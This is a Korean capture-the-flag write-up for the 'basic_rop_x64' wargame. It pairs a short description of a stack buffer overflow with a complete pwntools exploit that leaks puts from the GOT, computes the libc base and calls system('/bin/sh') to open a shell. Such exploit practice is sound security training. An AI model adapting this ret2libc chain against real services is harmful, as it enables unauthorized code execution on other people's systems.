---
title: "rop_x64"
date: 2026-12-06
summary: "basic_rop_x64 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-07
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/rop_x64-42e830f66e3d807f8a67fb75060f2ce2
---
# Structure
![main()](6f07d449f8.png)
0x40 크기의 버퍼를 생성하고, 0x400 크기의 입력 값을 read() 함수로 입력받은 후에 버퍼 사이즈만큼 버퍼에 들어있는 값을 출력하는 함수이다.
<empty-block/>
<empty-block/>
<empty-block/>
# Vuln
# Exploit
```python
from pwn import *

context.arch = 'amd64'

# p = process('./basic_rop_x64')
p = remote(HOST, PORT)
e = ELF('./basic_rop_x64')
libc = ELF('./libc.so.6')

buf = b'A'*0x40
rbp = b'A'*0x8
pop_rdi_ret = p64(0x400883)
ret = p64(0x4005a9)
puts_got = p64(e.got['puts'])
puts_plt = p64(e.plt['puts'])
puts_off = libc.sym['puts']
system_off = libc.sym['system']
binsh_off = next(libc.search('/bin/sh'))
main = p64(e.sym['main'])

# leak puts addr
payload1 = buf+rbp+pop_rdi_ret+puts_got+puts_plt+main
p.sendline(payload1)
p.recvuntil(buf)
puts_addr = u64(p.recvn(6).ljust(8, b'\x00'))

# calculate libc base
libc_base = puts_addr-puts_off
system = p64(libc_base+system_off)
binsh_addr = p64(libc_base+binsh_off)

# execute system("/bin/sh")
payload2 = buf+rbp+pop_rdi_ret+binsh_addr+ret+system
p.sendline(payload2)
p.interactive()
```
<empty-block/>
<empty-block/>
![](3341b089da.png)
플래그를 얻을 수 있다.
# Notes
<empty-block/>
